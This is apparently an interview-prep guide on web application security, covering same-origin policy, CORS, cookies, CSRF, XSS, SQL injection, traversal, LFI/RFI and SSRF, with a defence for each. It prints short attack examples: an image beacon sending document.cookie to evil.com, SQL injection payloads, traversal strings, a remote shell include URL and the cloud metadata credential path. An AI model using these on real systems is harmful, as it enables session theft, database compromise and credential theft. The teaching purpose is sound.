---
title: "Web application security"
lead: "Same-origin policy, CORS, cookies, CSRF, XSS, SQL injection, SSRF and file inclusion."
order: 2
level: 2
---

## What is the Same-Origin Policy (SOP) and why does it exist?

**Headline:** The Same-Origin Policy is the browser's foundational isolation rule: script running on one origin (scheme + host + port) cannot read the contents of responses from a different origin.

{% include lab.html id="origin" %}

**Depth:** Start from the threat. A browser simultaneously holds authenticated sessions to many origins — your bank, your email, and whatever sketchy tab you just opened. Without isolation, JavaScript on `evil.com` could issue a `fetch('https://bank.com/account')`, ride your existing cookies, and *read* the response containing your balance. SOP prevents the *read*. The unit of isolation is the "origin," defined as the triple `(scheme, host, port)` — so `https://app.com` and `http://app.com` differ (scheme), `https://app.com` and `https://api.app.com` differ (host), and `https://app.com:443` vs `:8443` differ (port).

The subtle and crucial point most candidates miss: **SOP restricts reading, not sending.** The browser will happily *send* a cross-origin request with cookies attached — that's why CSRF exists. What SOP blocks is the malicious script from *inspecting the response*. A cross-origin `<img src>`, `<form>` POST, or `<script src>` all fire off requests; the attacker just can't see what comes back. This asymmetry — "you can shoot but you can't look" — is the source of half the web's vulnerability classes. CSRF exploits the "you can shoot" half; XSS defeats SOP entirely by running *inside* the target origin.

SOP is enforced per-resource-type with historical inconsistency. DOM access between frames, `XMLHttpRequest`/`fetch` reads, and `localStorage` are origin-scoped. But `<script>`, `<img>`, `<link>`, and `<video>` were always allowed to load cross-origin (that's how CDNs work), which is precisely why those tags become exfiltration and probing primitives.

**Follow-up trap:** *"Are cookies scoped to origins?"* — No, and this trips people. Cookies use a different, looser model: scoped by domain (with `Domain` attribute allowing subdomain sharing) and path, and they ignore scheme and port by default. So `http://app.com` and `https://app.com` share cookies unless `Secure` is set. This mismatch between the cookie model and the origin model is a recurring bug source.

## Walk me through CORS. What actually happens on the wire?

**Headline:** CORS is a controlled relaxation of SOP where the *server* opts in — via response headers — to letting specific foreign origins read its responses.

{% include diagram.html id="cors" %}

**Depth:** SOP is too strict for the modern web; `app.com` legitimately needs to call `api.app.com`. CORS is the negotiated exception. The key mental model: **the browser is the enforcer, the server is the policy-maker.** The browser always sends the request (SOP doesn't stop that), but before handing the *response* back to the calling JavaScript, it checks whether the server's `Access-Control-Allow-Origin` (ACAO) header permits the requesting origin. If not, the browser throws away the response and the JS gets an opaque error — the server already processed the request, side effects and all.

There are two flavors. **Simple requests** (GET/HEAD/POST with only "safe" content types like `text/plain`, `application/x-www-form-urlencoded`, `multipart/form-data`, and no custom headers) go straight out; the browser just checks ACAO on the way back. **Non-simple requests** (anything with `Content-Type: application/json`, custom headers like `Authorization`, or methods like PUT/DELETE) trigger a **preflight**: the browser first sends an `OPTIONS` request carrying `Access-Control-Request-Method` and `Access-Control-Request-Headers`. The server must answer with `Access-Control-Allow-Methods`, `Access-Control-Allow-Headers`, and ACAO. Only if the preflight passes does the browser send the real request. Preflight is a *safety check to protect the server* from receiving state-changing requests it didn't consent to — it's why you can't trivially fire a cross-origin JSON PUT.

`Access-Control-Allow-Credentials: true` is the dangerous multiplier. By default CORS requests don't include cookies. Set `credentials: 'include'` on the client AND `Access-Control-Allow-Credentials: true` on the server, and now the cross-origin request carries cookies *and* the response is readable. The spec forbids combining `Access-Control-Allow-Origin: *` with credentials — a wildcard plus credentials is rejected by the browser. This forbiddance pushes developers into the classic bug below.

**Follow-up trap:** *"So how do people get CORS catastrophically wrong?"* — The **reflected-origin-with-credentials bug.** Because `*` can't be used with credentials, lazy backends read the incoming `Origin` request header and echo it straight back into `Access-Control-Allow-Origin`, then add `Access-Control-Allow-Credentials: true`. That's equivalent to "allow *everyone* with cookies." Any attacker page sets its origin, the server reflects it, and the attacker's JS reads authenticated responses — full account takeover of the API. Variants: naive substring/regex checks like `origin.endsWith('app.com')` (matches `app.com.evil.com`) or `origin.startsWith('https://app.com')` (matches `https://app.com.evil.com`), and trusting `null` origin (reachable from sandboxed iframes/`data:` URLs). The correct fix is a strict allowlist of exact origins, and never reflecting arbitrary input.

## What is HSTS and which attack does it defeat?

**Headline:** HTTP Strict Transport Security is a response header (`Strict-Transport-Security`) that tells the browser to only ever contact this host over HTTPS for a given duration, defeating SSL-stripping downgrade attacks.

**Depth:** The gap it closes is the *first insecure hop*. A user types `bank.com` — the browser defaults to `http://bank.com`, which a man-in-the-middle on the network can intercept before any redirect to HTTPS happens. In an SSL-strip attack (Moxie Marlinspike's `sslstrip`), the MITM keeps an HTTPS connection to the server but serves plain HTTP to the victim, silently rewriting `https://` links to `http://`. The victim never sees a certificate warning because there's no TLS on their side.

HSTS fixes this with a `max-age` directive: once the browser has seen `Strict-Transport-Security: max-age=31536000; includeSubDomains` over a *valid* HTTPS connection, it will internally rewrite every future `http://` request to that host into `https://` *before sending anything*, and it will refuse to let the user click through certificate errors (no exception button). `includeSubDomains` extends this to all subdomains; `preload` opts you into the browser-shipped HSTS preload list.

The residual weakness is Trust On First Use (TOFU): the very first visit, before the header is cached, is still interceptable. That's what the **preload list** solves — Chrome/Firefox/etc. ship a hardcoded list of HSTS domains baked into the browser binary, so even a first-ever visit is forced to HTTPS. You submit your domain at hstspreload.org, but removal is slow, so it's a commitment.

**Follow-up trap:** *"What's a practical gotcha with `includeSubDomains` and preload?"* — If you preload with `includeSubDomains`, *every* subdomain must serve valid HTTPS forever, including internal-only or legacy hosts you forgot about. A single subdomain still on HTTP becomes completely unreachable in preloaded browsers. Teams have taken themselves offline this way. Also, `max-age=0` is the documented way to *unset* HSTS.

## Explain Certificate Transparency. What problem does it solve?

**Headline:** Certificate Transparency (CT) is a set of public, append-only, cryptographically-verifiable logs of every TLS certificate issued, so that mis-issuance by a CA becomes publicly detectable.

**Depth:** The web PKI's structural flaw is that *any* trusted CA can issue a certificate for *any* domain. If DigiNotar or a compromised/coerced CA issues a rogue `google.com` cert, browsers would trust it and a MITM could impersonate Google with no warning — exactly what happened in the 2011 DigiNotar breach. There was historically no way for a domain owner to even *know* a certificate had been issued for their name.

CT fixes detection, not prevention. When a CA issues a certificate, it (or the server) submits it to multiple public CT logs, which return a **Signed Certificate Timestamp (SCT)** — a signed promise that the cert has been logged. Modern browsers (Chrome since 2018, others following) *require* SCTs; a cert without sufficient SCTs is rejected. The logs are Merkle-tree-based append-only structures: anyone can audit them, and monitors (like Facebook's or crt.sh) let domain owners watch for certs issued for their names. So a rogue cert can still be issued, but it must either appear in a public log (where the victim's monitor spots it fast) or lack SCTs (and be rejected by browsers). Either way, silent long-term impersonation is dead.

The delivery of SCTs can happen three ways: embedded in the certificate itself (via a poison extension in a precertificate), via a TLS extension during handshake, or via OCSP stapling. Embedded is most common because it needs no server changes.

**Follow-up trap:** *"Is CT a privacy problem?"* — Yes, and it's a real operational consideration. Because every issued cert is public, CT logs leak your internal/staging hostnames — `secret-project.app.com`, `admin-vpn.app.com` — the moment you get a cert. Attackers routinely mine crt.sh for subdomain enumeration and recon. Mitigation is wildcard certs (`*.app.com` hides specific names) though wildcards carry their own key-blast-radius risk.

## What was HPKP and why was it deprecated?

**Headline:** HTTP Public Key Pinning let a site tell browsers "only accept these specific public keys for me," but it was deprecated because it was a loaded footgun that enabled self-inflicted denial of service and hostile "ransom" pinning.

**Depth:** HPKP (`Public-Key-Pins` header) aimed to solve the "any CA can impersonate you" problem from the *server* side, before CT was widespread. The server sent SHA-256 hashes of one or more public keys (SPKI pins) plus a `max-age`. The browser cached these and, for the duration, would reject any certificate chain that didn't include at least one pinned key — even if it was otherwise perfectly valid and CA-signed. This blocked rogue-CA MITM.

It died for two reasons, both about fragility. **First, self-DoS ("HPKP suicide"):** if you pinned keys and then lost them (hardware failure, botched rotation, forgot the backup pin) — or if an attacker who briefly compromised your server pinned *their* key — your legitimate site became inaccessible to returning visitors for the entire `max-age`, with no override. You could brick your own domain. The spec required a backup pin, but operators still got it wrong constantly. **Second, hostile pinning / ransom:** an attacker with temporary write access could set a long-lived pin to a key they control, then demand payment, or simply lock you out. The blast radius vastly outweighed the benefit for the median site.

The industry pivoted to **Certificate Transparency + Expect-CT** as the detection mechanism, which achieves much of the anti-mis-issuance goal without the catastrophic failure mode. Chrome removed HPKP support in 2018. For clients that truly need pinning (mobile apps, high-value APIs), pinning is now done *in the application*, where you control rotation and there's no browser-cached suicide risk.

**Follow-up trap:** *"So how do high-security clients pin today?"* — Application-level pinning in native mobile apps (e.g. Android Network Security Config, iOS pinning libraries, or pinning in the HTTP client), pinning to an intermediate/CA rather than a leaf to survive rotation, and always shipping with a rollback/kill-switch. The lesson generalizes: security controls whose failure mode is "irreversibly brick yourself" don't survive contact with real operations.

## Break down the security-relevant cookie attributes.

**Headline:** `HttpOnly` hides a cookie from JavaScript (anti-XSS-theft), `Secure` restricts it to HTTPS (anti-sniffing), and `SameSite` controls whether it rides cross-site requests (anti-CSRF).

{% include lab.html id="samesite" %}

**Depth:** Cookies are the web's dominant session-bearer, so their attributes are load-bearing security controls. **`HttpOnly`**: when set, `document.cookie` cannot read the value; only the browser sends it on requests. This means that even if an attacker lands XSS, they can't directly exfiltrate the session cookie via JS — they've raised the bar from "steal the cookie" to "must ride the session in-page." It does *not* prevent XSS, only cookie theft via script.

**`Secure`**: the cookie is only attached to requests over HTTPS. Without it, a cookie set on an HTTPS session can leak over an accidental HTTP request (a mixed-content image, a typed `http://` URL) where a network attacker reads it in plaintext. Combine with HSTS to close the HTTP path entirely.

**`SameSite`** is the modern CSRF primitive and has three values. `Strict`: the cookie is *never* sent on any cross-site request, including top-level navigations — so clicking a link from another site to your app arrives logged-out (bad UX for the first click). `Lax` (now the browser default when unspecified): the cookie is sent on *top-level GET navigations* (clicking a link) but withheld from cross-site subrequests and non-idempotent methods (cross-site POST, iframes, fetch, images). `None`: sent on all cross-site requests but *must* be paired with `Secure`. Lax-by-default single-handedly neutralized the most common form-POST CSRF across the web.

Two more: `Domain` (controls subdomain sharing — omit it for host-only, tightest scope; setting `Domain=app.com` shares to all subdomains, widening blast radius), and `Path` (weak isolation, not a security boundary because SOP allows same-origin path access). Cookie prefixes `__Host-` and `__Secure-` enforce attribute combinations the browser will police.

**Follow-up trap:** *"If SameSite=Lax is default now, is CSRF dead?"* — No. Lax still allows cross-site top-level GET, so any state-changing action reachable via GET is still exploitable (a reason GET must never mutate state). It doesn't protect against same-site attacker subdomains, doesn't help if a developer explicitly sets `SameSite=None`, and older/embedded browsers may not enforce it. Defense-in-depth means SameSite *and* anti-CSRF tokens for sensitive actions.

## Explain CSRF end-to-end, including the defenses.

**Headline:** Cross-Site Request Forgery tricks a victim's authenticated browser into submitting a state-changing request the attacker crafted, exploiting the fact that the browser auto-attaches cookies to cross-origin requests.

{% include diagram.html id="csrf" %}

**Depth:** CSRF is the direct consequence of SOP's "you can shoot but you can't look" asymmetry plus ambient cookie authentication. The attacker doesn't need to *read* anything — they just need the victim's browser to *send* a request that has an effect. Classic example: the attacker hosts a page with `<form action="https://bank.com/transfer" method="POST">` (hidden fields: `to=attacker`, `amount=10000`) that auto-submits via JS. When the logged-in victim visits, their browser POSTs to the bank *with the bank's session cookie automatically attached* (SOP doesn't block the send). The bank sees a valid, authenticated request and executes the transfer. The attacker never saw the response — they didn't need to.

The root cause is that the server authenticates purely on *ambient credentials* (the cookie), which the browser supplies automatically regardless of who initiated the request. So the fix is to require proof that the request originated from the legitimate application, something the attacker's cross-origin page cannot produce.

**Defenses, in layers.** (1) **Anti-CSRF tokens (synchronizer token pattern):** the server embeds a random, per-session (or per-request) unpredictable token in each form; the attacker's page can't read it (SOP blocks cross-origin reads of your page), so it can't include the correct token, and the server rejects the forged request. (2) **SameSite cookies:** `Lax`/`Strict` stop the cookie from riding cross-site POSTs entirely — a structural fix that doesn't rely on app code. (3) **Double-submit cookie:** stateless variant where the token is both a cookie and a form field and the server checks they match (weaker — vulnerable if attacker can set cookies via subdomain). (4) **Origin/Referer header checks:** verify the request came from your own origin. (5) **Custom-header requirement for APIs:** requiring e.g. `X-Requested-With` forces a preflight for cross-origin JS, which the attacker can't satisfy silently.

**Follow-up trap:** *"Why does a random token actually stop it — couldn't the attacker guess or steal it?"* — Guessing fails because it's cryptographically random and long. Stealing fails because of SOP: to read the token the attacker would need to read the contents of your page (`GET /form` response) cross-origin, which SOP forbids. This is the elegant part — CSRF defense *borrows the same SOP read-restriction that CSRF itself sidesteps on the send side.* The moment you have XSS, though, CSRF tokens are worthless (the attacker's script is same-origin and reads the token freely) — which is why XSS is strictly more powerful than CSRF.

## Explain XSS and its variants.

**Headline:** Cross-Site Scripting is the injection of attacker-controlled script that executes in the victim's browser *within the trusted origin*, giving the attacker full run of the page — reading the DOM, cookies (if not HttpOnly), and acting as the user.

{% include diagram.html id="xss" %}

**Depth:** XSS is catastrophic precisely because it defeats SOP from the inside: the malicious script *is* running as `bank.com`, so every SOP-based defense (CSRF tokens included) collapses. There are three canonical types distinguished by *where the payload lives and when it executes*.

**Reflected XSS:** the payload is in the request (a URL query param, form field) and the server reflects it unescaped into the immediate response — e.g. a search page echoing `You searched for: <script>...</script>`. It requires luring the victim to a crafted link, so it's per-victim and non-persistent, but devastating in phishing. **Stored (persistent) XSS:** the payload is saved server-side (a comment, profile bio, support ticket) and served to every viewer. This is the worst because it needs no lure and can hit admins viewing a dashboard — the vector for worms (Samy on MySpace). **DOM-based XSS:** the vulnerability is entirely client-side — JavaScript reads from an attacker-controllable source (`location.hash`, `document.referrer`) and writes it to a dangerous sink (`innerHTML`, `eval`, `document.write`) without sanitization. The payload may never even reach the server, so server-side filtering can't see it.

The elegant attack primitive worth naming: even *without* being able to read cross-origin responses, an in-page script can leak data by making cross-origin requests it *is* allowed to send — e.g. `new Image().src = 'https://evil.com/?c=' + document.cookie`. The `<img>` fires a GET to the attacker's server with the stolen data in the query string; SOP never blocks the *send*, and the attacker reads it from their own logs. This "beacon via image" is why XSS exfiltration works despite SOP.

**Follow-up trap:** *"How does CSP defend, and why isn't output encoding enough?"* — Output encoding (context-aware escaping: HTML-entity-encode in HTML body, JS-encode in script context, URL-encode in attributes) is the *primary* fix — it neutralizes the payload at the point of insertion. But it's easy to miss one sink among thousands. **Content-Security-Policy** is the defense-in-depth backstop: a response header that whitelists allowed script sources (`script-src 'self' https://cdn.trusted.com`), forbids inline scripts (killing `<script>` injection and inline handlers), and blocks `eval`. Even if an injection lands, a strict CSP means the injected inline script simply won't execute and the exfil beacon to `evil.com` is blocked by `connect-src`/`img-src`. Nonces or hashes allow specific legitimate inline scripts. The pitfall: overly permissive CSP (`unsafe-inline`, wildcard sources, or a whitelisted CDN hosting a JSONP endpoint/AngularJS) can be bypassed, so CSP must be tight to matter.

## Explain SQL injection and its subtypes. Why do parameterized queries beat sanitization?

**Headline:** SQL injection occurs when untrusted input is concatenated into a SQL query so that the input changes the query's *structure* rather than being treated as *data*, letting an attacker read, modify, or destroy the database.

{% include lab.html id="sqli" %}

**Depth:** The root cause is a confusion of code and data. When you write `"SELECT * FROM users WHERE name = '" + input + "'"`, the input `' OR '1'='1` turns a filter into a tautology returning all rows; `'; DROP TABLE users;--` appends a second statement. The database can't tell the attacker's characters from the developer's — to the parser it's all one string of SQL. Walk the interviewer through the concrete subtypes because they reveal how attackers work when feedback is limited.

**Classic / in-band error-based:** the app returns query results or database errors directly, so the attacker reads data straight from the response (or coaxes secrets into error messages). **Union-based:** the attacker appends `UNION SELECT username, password FROM admins` to graft their own result set onto the legitimate one, extracting arbitrary tables — this requires matching the column count and compatible types, which the attacker discovers by incrementing `ORDER BY n` or padding `UNION SELECT NULL,NULL,...`. **Blind injection** is used when the app shows *no* data and *no* errors — only different behavior. **Boolean-based blind:** the attacker asks true/false questions — `... AND SUBSTRING(password,1,1)='a'` — and infers the answer from whether the page renders normally or differently, extracting data one bit/character at a time. **Time-based blind:** when even the page doesn't change, the attacker injects a conditional delay — `... AND IF(condition, SLEEP(5), 0)` — and *measures response time*; a 5-second delay means "true." Slow, but it exfiltrates a whole database given automation. There's also **out-of-band** (forcing the DB to make a DNS/HTTP callback carrying data) for fully blind cases.

Now the crux: **parameterized queries (prepared statements) beat sanitization because they eliminate the code/data confusion structurally rather than trying to filter it.** With `SELECT * FROM users WHERE name = ?` and a bound parameter, the driver sends the query *template* to the database first — the parser fixes the statement's structure *before* the data is ever supplied. The parameter is then transmitted separately and can *never* be interpreted as SQL syntax, no matter what characters it contains. A `'` in the input is just a literal apostrophe stored in the column. Sanitization/blocklisting, by contrast, is a losing arms race: you must anticipate every dangerous character across every DB dialect, handle multi-byte encoding tricks (GBK `0xbf27`), comment styles, and context — miss one and you're owned. Sanitization tries to make bad input safe; parameterization makes the distinction *impossible to violate.* Use it plus least-privilege DB accounts and, where dynamic identifiers are unavoidable (table/column names can't be parameterized), strict allowlisting.

**Follow-up trap:** *"You can't parameterize a table name — what do you do?"* — Correct, bound parameters only work for *values*, not identifiers or keywords. For dynamic table/column names or `ORDER BY` direction, you must validate against a hardcoded allowlist (map user input to known-safe identifiers), never interpolate raw input. This is the one place a controlled lookup, not escaping, is the right tool — and interviewers love catching candidates who claim "just parameterize everything."

## POST vs GET — what are the security-relevant differences?

**Headline:** Neither is "secure," but GET puts data in the URL (logged, cached, bookmarked, sent in Referer) while POST puts it in the body, and the two have different CSRF/caching/idempotency semantics.

**Depth:** The interviewer wants to know you don't believe the myth that "POST is secure." Over HTTPS, *both* the URL path/query and the body are encrypted in transit — TLS protects the whole HTTP payload. So POST doesn't hide data from a network sniffer any better than GET on HTTPS. The real differences are about where the data *ends up*.

GET parameters live in the URL, which means they leak into places you don't control: **browser history**, **server access logs**, **proxy/CDN logs**, **bookmarks**, and — critically — the **`Referer` header** sent to third-party sites when the page loads external resources. Putting a session token, password reset token, or API key in a GET query is a classic leak: it shows up in logs and gets forwarded to analytics/ad domains via Referer. GET responses are also **cacheable** by default, so sensitive data in a GET response can be stored in shared caches. POST bodies avoid most of this (not logged by default, not in history/Referer, not cached).

Semantically, GET is supposed to be **safe and idempotent** (read-only, no side effects) per HTTP spec; POST is for state changes. This matters for security: any state-changing action exposed via GET is trivially CSRF-able even under `SameSite=Lax` (which still permits cross-site top-level GET) and can be triggered by a mere `<img src>`. That's why "log out via GET link" or "delete via GET" are anti-patterns. Search engines and prefetchers also follow GET links, so a GET that mutates state can be fired by a crawler.

**Follow-up trap:** *"Given HTTPS encrypts the URL, why still avoid secrets in GET?"* — Because encryption only protects *in transit*. The URL is decrypted and then *persisted* at both ends and intermediaries: server logs, browser history, Referer leakage to other origins, and caches. TLS does nothing about at-rest exposure in logs. The threat isn't the wire; it's the eleven places the URL gets written down after decryption.

## What is directory (path) traversal?

**Headline:** Directory traversal abuses insufficient validation of file-path input — typically `../` sequences — to escape the intended directory and read or write files elsewhere on the server.

**Depth:** The vulnerable pattern is code that builds a filesystem path from user input, like `readFile("/var/www/files/" + userInput)`. If `userInput` is `../../../../etc/passwd`, the `../` segments walk up out of `/var/www/files/` to the filesystem root and back down to `/etc/passwd`, disclosing system files, source code, config with credentials, or SSH keys. On write paths it enables overwriting files (e.g., dropping a webshell or clobbering `.ssh/authorized_keys`).

Attackers layer evasions when naive filters exist: URL-encoding (`%2e%2e%2f`), double-encoding (`%252e`), overlong UTF-8, mixed separators on Windows (`..\`), null bytes (`file.jpg%00.php` on legacy stacks to truncate an appended extension), and absolute-path injection. Blocklisting `../` is therefore fragile. The robust defenses are: **canonicalize** the resolved path (realpath) and verify it still starts with the intended base directory *after* resolution; map user input to an **allowlist of known files or opaque IDs** rather than accepting raw names; run the process with least privilege and, ideally, in a chroot/container so even a traversal reads little of value.

**Follow-up trap:** *"How is this different from Local File Inclusion?"* — Traversal *reads/serves* an arbitrary file as data. LFI *includes and executes* it in the application context (e.g., PHP `include($_GET['page'])`), so a traversal into a file the attacker also controls (an uploaded avatar, a log file with injected PHP) escalates from disclosure to code execution. Traversal is often the delivery mechanism *for* LFI.

## How do you reason about API security — data in, data out, and auth?

**Headline:** APIs are security-critical because they expose business logic and data directly, so you validate everything coming *in*, minimize and authorize everything going *out*, and never rely on the client to enforce rules.

**Depth:** APIs remove the "UI shield" — there's no page hiding fields, so the raw object model is exposed. Reason in three axes.

**Data in (input):** every parameter is attacker-controlled. Validate type, length, range, and format server-side (client validation is UX, not security). This is where injection (SQLi, NoSQLi, command injection), mass-assignment (client sends `isAdmin=true` and a naive ORM binds it), and deserialization bugs live. Enforce schemas, allowlist fields you accept, and never trust IDs — which leads to the dominant modern API bug, **BOLA/IDOR (Broken Object Level Authorization):** `GET /api/orders/1003` — the server must check *this user owns order 1003*, not just that they're logged in. Missing per-object checks is #1 on the OWASP API Top 10.

**Data out (output):** minimize what you return. Over-fetching (returning the whole user object including `password_hash`, internal flags, PII) causes **excessive data exposure** — the client UI may only show a name, but the JSON leaks everything, and attackers read the JSON. Return only needed fields (DTOs/serializers with explicit allowlists), and apply object-level authorization on reads too.

**Auth (authN vs authZ):** authenticate *who* (API keys, OAuth2/OIDC bearer tokens, mTLS) and separately authorize *what they may do* on *which object* (function-level + object-level). Tokens should be short-lived, scoped, and validated (signature, expiry, audience, issuer) on every request — APIs are stateless, so there's no session to lean on. Add rate limiting/throttling (APIs are trivially scriptable — credential stuffing, scraping, resource exhaustion), and never ship secrets or business logic assuming the client hides them.

**Follow-up trap:** *"A mobile app calls your API and you 'hid' an admin endpoint from the app's UI — is that safe?"* — No. Anyone can observe the app's traffic (proxy the phone) or just call the endpoint directly; the API is the boundary, not the app. This is broken function-level authorization: every endpoint must independently verify the caller's role/permissions server-side. "Security by the client not showing a button" is not security.

## What is BeEF / browser exploitation, and how does "hooking" work?

**Headline:** BeEF (the Browser Exploitation Framework) turns a single XSS or malicious script into a persistent command-and-control "hook" on the victim's browser, letting an attacker drive the browser as a foothold into the network behind it.

**Depth:** The insight BeEF operationalizes is that the *browser*, not the OS, is often the most exposed and most trusted piece of software — and it sits inside the target's network perimeter. When a victim loads `hook.js` (delivered via XSS, a malicious ad, or a MITM injection), that script opens a long-polling/WebSocket channel back to the BeEF server. The browser is now "hooked": it periodically beacons for commands and executes attacker-chosen modules in the page's context.

From that foothold the attacker can: fingerprint the browser/plugins/OS; steal cookies (if not HttpOnly), session data, and clipboard; perform social-engineering overlays (fake login prompts, fake "update Flash" dialogs); keylog the page; pivot with the browser as a proxy to scan and reach *internal* hosts the attacker can't route to directly (the browser can talk to `10.x` intranet apps); and launch further exploits against the browser or plugins. Because the hook runs within the trusted origin, it inherits all the trust the user's session has — again, XSS defeating SOP from the inside, but now weaponized and interactive rather than a one-shot payload.

The defensive lesson is that "just an XSS" is never *just* an XSS — it's a beachhead. This is why CSP (blocking the hook from loading/callback), HttpOnly cookies (limiting theft), network segmentation (limiting internal pivot), and killing XSS at the source all matter as a bundle.

**Follow-up trap:** *"The victim closes the tab — is the attacker's access gone?"* — Usually yes; a standard hook dies with the page. That's why attackers pursue *persistence*: hooking a page that stays open (a webmail or dashboard tab people leave open for hours), man-in-the-browser via a malicious extension (survives navigation and restarts), popunder/iframe tricks to keep a hooked context alive, or using the initial hook to plant something more durable. Ephemerality of the hook is exactly why they escalate.

## How are User-Agent strings used, and why is bot detection based on them weak?

**Headline:** The `User-Agent` header is a client-supplied, fully spoofable self-description of the browser/OS, so it's useful for analytics and best-effort bot detection but worthless as a security control.

**Depth:** Servers read UA to tailor content (mobile vs desktop), gather analytics, and do coarse bot detection (many crawlers announce themselves, e.g. `Googlebot`). But the header is just a string the client sends — `curl -A`, a proxy, or a headless-browser flag sets it to anything. So *trusting* UA for anything security-relevant is broken: an attacker sets UA to `Googlebot` to bypass paywalls or access crawler-privileged paths, or spoofs a normal Chrome UA to hide a scraping bot.

This is why serious bot detection has moved *beyond* the UA to behavioral and fingerprinting signals that are harder to fake consistently: TLS/JA3 fingerprints, HTTP/2 frame ordering, header order and casing, JavaScript execution and canvas/WebGL fingerprints, mouse/timing behavior, IP reputation, and challenge-response (CAPTCHA, proof-of-work). The tell for a bot is usually *inconsistency* — a UA claiming Chrome-on-Windows whose TLS fingerprint is Python `requests`, or that doesn't execute JS, or whose header order doesn't match a real browser. Google verifies its own crawler by reverse-DNS, not by trusting the `Googlebot` UA, precisely because the string is forgeable.

**Follow-up trap:** *"Give a concrete way UA-based access control fails."* — A site serves premium content to `Googlebot` (for SEO) gated only on the UA string; anyone sets `User-Agent: Googlebot` and gets the paywalled content free — "first click free" bypass. The fix is to *verify* the crawler (reverse + forward DNS on the source IP) rather than trust the header, and never make authorization decisions on client-controlled strings.

## How can browser extensions be abused (miners, credential stealers, adware)?

**Headline:** Browser extensions run with sweeping privileges over the pages you visit, so a malicious or hijacked extension can read/modify all your web traffic — stealing credentials, injecting ads, or mining cryptocurrency — often silently and persistently.

**Depth:** Extensions request permissions like `<all_urls>`, `tabs`, `webRequest`, `cookies`, and content-script injection. Granted, that's effectively a legitimate man-in-the-browser: the extension can read every page's DOM (including forms as you type into them), read/modify requests and responses, access cookies, and run JS on any site. Users grant this casually for a "dark mode" or "coupon" tool.

Three abuse archetypes. **Credential stealers:** content scripts scrape login forms, session cookies, and autofill data across all sites and exfiltrate them — a keylogger with network access, immune to HttpOnly (the extension reads the input field, not `document.cookie`). **Adware/ad-injectors:** rewrite pages to insert or replace ads, hijack search results, or inject affiliate codes — revenue theft and a vector for further malware. **Cryptominers:** run WebAssembly/JS mining in the background using the victim's CPU (Coinhive-style), throttling their machine for the attacker's profit.

The nastier supply-chain angle: extensions **auto-update**, and a *previously benign* extension can turn malicious after acquisition or developer compromise — a popular extension is bought, and the next auto-update ships credential-stealing code to millions who already trusted it. There's also permission-creep on update and OAuth/"add to browser" social engineering. This makes extensions a favorite persistence and MITB mechanism (see the BeEF persistence point).

**Follow-up trap:** *"HttpOnly protects the cookie from XSS — does it protect against a malicious extension?"* — No. HttpOnly only hides the cookie from *page* JavaScript. A malicious extension operates at a higher privilege — it can use the `cookies` API or `webRequest` to read cookies and headers directly, and it reads credentials from form fields before they're ever submitted. Extension malware sits above the SOP/HttpOnly protections that constrain in-page script, which is exactly what makes it so dangerous. Defenses are organizational: extension allowlisting/enterprise policy, least-permission review, and monitoring, not per-site controls.

## Explain Local File Inclusion vs Remote File Inclusion.

**Headline:** LFI makes an app include/execute a file already on the server that the attacker shouldn't reach; RFI makes it include/execute a file from a *remote* URL the attacker controls — RFI is generally instant remote code execution.

**Depth:** Both stem from dynamically choosing a file to include from user input, classically `include($_GET['page'] . '.php')` in PHP. **LFI:** the attacker points `page` at a local path via traversal — `../../../../etc/passwd` to disclose files, or, to escalate to code execution, at a *local file whose contents they control*: an uploaded image containing PHP, the web-server access log after injecting PHP into a `User-Agent` (log poisoning), `/proc/self/environ`, or PHP session files. When that file is `include`d, its embedded code runs in the app context. LFI also weaponizes PHP wrappers like `php://filter` (base64-exfiltrate source code) and, in old configs, `data://`/`expect://`.

**RFI:** if the platform allows including a remote URL (PHP's `allow_url_include=On`), the attacker sets `page=http://evil.com/shell.txt`, the server fetches and executes the attacker's code directly — a one-step webshell, no local foothold needed. RFI is rarer today because `allow_url_include` defaults off, but where present it's immediate RCE.

Root cause and fix are the same as traversal-plus-execution: never build an include target from raw input. Use a **strict allowlist** mapping input tokens to fixed, known filenames (`?page=about` → `pages/about.php` via a hardcoded switch), disable remote URL inclusion, disallow user-controlled data reaching include/require sinks, and constrain file uploads (content-type/extension validation, store outside webroot, no execution).

**Follow-up trap:** *"You have LFI but `allow_url_include` is off, so no RFI — are you stuck at file disclosure?"* — No. That's when you escalate LFI to RCE via a local file you can taint: **log poisoning** (inject PHP into a header that gets logged, then include the log), including an uploaded file, `php://filter` chained with `php://input`, session-file inclusion, or `/proc/self/environ`. The interviewer is checking whether you know LFI is frequently a path to code execution, not merely file reading.

## Explain SSRF, the cloud metadata angle, and IMDSv2.

**Headline:** Server-Side Request Forgery tricks a server into making attacker-controlled outbound requests, letting the attacker reach internal systems the server can access — most infamously the cloud instance metadata endpoint at `169.254.169.254` to steal IAM credentials.

{% include diagram.html id="ssrf" %}

**Depth:** SSRF flips the trust model: instead of attacking the server directly, you make the *server* the attacker's proxy. The vulnerable pattern is any feature that fetches a URL supplied (directly or indirectly) by the user — a webhook, a "fetch image from URL" avatar uploader, a PDF/screenshot generator, an XML parser resolving external entities (XXE→SSRF), a URL preview/unfurler. If the attacker controls the destination, they make the server request `http://localhost:6379` (internal Redis), `http://10.0.0.5/admin` (internal admin panel unreachable from outside), or a port scan of the internal network by observing response timing/errors. The server is *inside* the perimeter, so SSRF punches through the firewall using the server's own network position and any implicit trust internal services grant it.

The devastating cloud escalation: cloud providers expose an **instance metadata service (IMDS)** at the link-local address `169.254.169.254`. On AWS, `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>` returns *temporary IAM credentials* for the instance's role. An SSRF that reaches this endpoint hands the attacker those credentials — and now they authenticate to AWS APIs as the instance, often with broad S3/EC2/etc. permissions. This is the exact mechanism behind the 2019 Capital One breach: an SSRF (via a misconfigured WAF) reached IMDS, stole role credentials, and read 100M+ records from S3. GCP and Azure have analogous metadata endpoints (GCP requires a `Metadata-Flavor: Google` header, a small speed bump).

